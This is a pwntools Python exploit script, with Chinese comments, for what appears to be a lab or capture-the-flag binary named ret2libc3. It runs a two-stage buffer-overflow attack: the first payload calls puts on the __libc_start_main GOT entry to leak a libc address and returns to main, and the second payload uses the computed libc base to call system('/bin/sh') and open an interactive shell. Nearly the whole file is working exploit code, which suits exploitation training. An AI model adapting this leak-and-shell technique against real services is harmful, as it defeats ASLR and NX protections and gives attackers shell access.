#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - ret2libc3
靶机: ret2libc3 (i386, NX enabled, No PIE, No Canary, Partial RELRO)

与前两题的区别: 二进制里既没有 system, 也没有 "/bin/sh", 连 system@plt 都没有。
唯一能用的只有 gets / printf / puts 这些基本函数的 PLT, 以及它们对应的 GOT 表项。

思路(两段式):
    第一段: 调用 puts(got['__libc_start_main']) 把 libc 中该函数的真实地址打印出来,
            然后返回到 main 重新执行, 为第二段留出再次溢出的机会;
    第二段: 用"真实地址 - 符号偏移"得到 libc 基址, 加上 system 与 "/bin/sh" 的偏移,
            再打一次普通的 ret2libc1 式 payload。

为什么选 __libc_start_main:
    它是程序启动时就一定会被解析的函数, GOT 表项在 main 执行前已填好真实地址;
    且它在 libc 中有导出符号, 偏移可直接从 libc 文件读出。
"""
from pwn import *

context(arch='i386', os='linux', log_level='debug')

elf  = ELF('./ret2libc3')
libc = ELF('/lib/i386-linux-gnu/libc.so.6', checksec=False)   # 若不存在, 改用 /usr/lib/i386-linux-gnu/libc.so.6

puts_plt = elf.plt['puts']
gets_plt = elf.plt['gets']
main     = elf.symbols['main']
got_lsm  = elf.got['__libc_start_main']

log.info('puts@plt = %#x, main = %#x, got[__libc_start_main] = %#x' % (puts_plt, main, got_lsm))

p = process('./ret2libc3')
libs = p.libs()                              # 诊断: 进程真实加载的库及其基址
log.info('libs = %s' % {k: hex(v) for k, v in libs.items()})

p.recvuntil(b'Can you find it !?')          # 第一次 main 的提示(printf 无换行)

# ---------- 第一段: 泄露 libc ----------
payload1  = b'A' * 112
payload1 += p32(puts_plt)                   # main 的返回地址 -> puts
payload1 += p32(main)                       # puts 的返回地址 -> 回到 main, 准备第二段
payload1 += p32(got_lsm)                    # puts 的参数: 要打印的地址

p.sendline(payload1)

leak = u32(p.recv(4))                       # puts 输出直到 \x00, 取前 4 字节即为该函数地址
libc_base = leak - libc.symbols['__libc_start_main']
system    = libc_base + libc.symbols['system']
binsh     = libc_base + next(libc.search(b'/bin/sh'))

log.info('与 p.libs() 交叉验证:')
log.info('  computed libc_base = %#x' % libc_base)
for k, v in libs.items():
    if 'libc.so.6' in k:
        log.info('  actual   libc_base = %#x  (%s)' % (v, k))
        log.info('  diff = %#x' % (libc_base - v))
log.info('  符号偏移: __libc_start_main=%#x system=%#x binsh=%#x' % (
    libc.symbols['__libc_start_main'], libc.symbols['system'], next(libc.search(b'/bin/sh'))))

log.success('leak(__libc_start_main) = %#x' % leak)
log.success('libc_base = %#x' % libc_base)
log.success('system = %#x, /bin/sh = %#x' % (system, binsh))

# ---------- 第二段: system("/bin/sh") ----------
p.recvuntil(b'Can you find it !?')          # 第二次 main 的提示

payload2  = b'A' * 104                     # 第二次进入 main 时偏移是 0x64（实测），填 0x64+4
payload2 += p32(system)
payload2 += p32(0xdeadbeef)                 # 假返回地址
payload2 += p32(binsh)

p.sendline(payload2)
p.interactive()
